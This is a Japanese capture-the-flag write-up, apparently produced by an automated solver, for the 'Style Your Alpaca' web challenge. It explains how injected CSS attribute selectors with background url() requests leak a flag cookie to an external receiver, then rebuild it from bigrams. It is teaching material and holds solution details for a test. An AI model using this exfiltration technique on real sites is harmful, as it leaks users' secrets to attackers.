# Style Your Alpaca

| 項目 | 内容 |
| --- | --- |
| 大会 | AlpacaHack Daily |
| 問題番号 | style-your-alpaca |
| カテゴリ | web |
| 配点 | 1 |
| 状態 | 解決済み（公式判定で正解: 2026-11-24 12:43 JST） |
| Flag | `⟦answer:alpacahack-daily/style-your-alpaca.md#flag⟧` |
| Flag照合 | 公式判定で正解した文字列と一致 |
| タグ | css-injection, attribute-selector, admin-bot, csp, exfiltration |
| 問題URL | https://alpacahack.com/daily/challenges/style-your-alpaca |
| METIS run | `55f65b03d406493ea434886f895bf20c` |

## 概要

FLAG cookie が span の data-flag 属性に描画され、artwork パラメータが <style> に |safe で注入される。CSP は img-src * のみ外部許可なので、CSS 属性セレクタ + background url() で flag を外部 receiver に漏らす。

## 解析

JS は CSP で不可だが style-src 'unsafe-inline' と img-src * が許可。artwork は CSS 注入可能。flag は [A-Z]{1,6} で短く、data-flag の ^= $= *= セレクタで先頭/末尾/bigram 集合を取得できる。ダングリングマークアップは閉じ引用符が無く、HTML エスケープで title からも閉じられず不可。同一プロパティの cascade 上書きは custom property (--aN: url()) と background-image の多重レイヤー var(--aN,none) で回避。URL 長 (~64KB) 制限のため bigram はチャンク分割。

## 解法

1) 第1回 visit: [data-flag^="⟦answer:alpacahack-daily/style-your-alpaca.md:solution#1⟧"] と bigram [data-flag*=XY] ごとに --aN:url(RECEIVER?k=KEY) を設定、span.flag に background-image:var(--a0,none),... を !important で適用。bigram は3回に分割して bot に report。2) 受信キーから先頭/末尾/bigram 集合に一致する文字列 (長さ1-6) を列挙。3) 候補に対し [data-flag="⟦answer:alpacahack-daily/style-your-alpaca.md:solution#2⟧"] の完全一致ルールで再度 visit し一意に確定。

## 使用したスクリプト

- [style-your-alpaca-solver.py](files/style-your-a/style-your-alpaca-solver.py)

## 学び・再利用できる手法

- 同一プロパティの複数ルールは後勝ち: custom property + 多重 background レイヤーで全一致を同時に漏らす
- 長さ制限のある secret は bigram 集合 + 先頭末尾で再構成し、完全一致で検証
- ダングリングマークアップは閉じ引用符の有無と autoescape を確認

- **CSS attribute selector exfiltration with var() layered backgrounds**（web）: 属性値を ^= $= *= セレクタで判定し、一致ごとに別 custom property に url() を入れて多重 background-image で一括フェッチさせる。
  - 適用条件: CSS 注入可能、style-src unsafe-inline、img-src が外部許可、secret が属性に出る
- **Reconstruct short secret from bigram set**（web）: 先頭/末尾/bigram の存在集合から候補を列挙し、完全一致セレクタで検証して確定する。
  - 適用条件: secret が短く文字種が小さい

## METISの記録

- 期間: 2026-11-24 11:59 JST 〜 2026-11-24 12:43 JST
- 使用アクション数: 4（official_flag_submission_browser ×1, read_only_artifact_analysis ×3）
- 判定方式: official_browser_observed

### 提出履歴

| 時刻 | 判定 | 回数 |
| --- | --- | --- |
| 2026-11-24 12:43 JST | correct | 1 |

### 配布ファイル・取得データ

| ファイル | サイズ | SHA-256 |
| --- | --- | --- |
| 00-problem.html | 386,379 | `15844bce3edc7da859ac22b6a4e7ce6b5f697d5dc5e69e519d4146f20cb89739` |
| 01-00-style-your-alpaca.tar.gz | 28,358 | `82463cc8cdc35f1052c059b7435a9c9baa17b42c48cb8f41e8bb681f668ba8f5` |

<sub>METIS writeup — 更新: 2026-11-24 12:43 JST</sub>
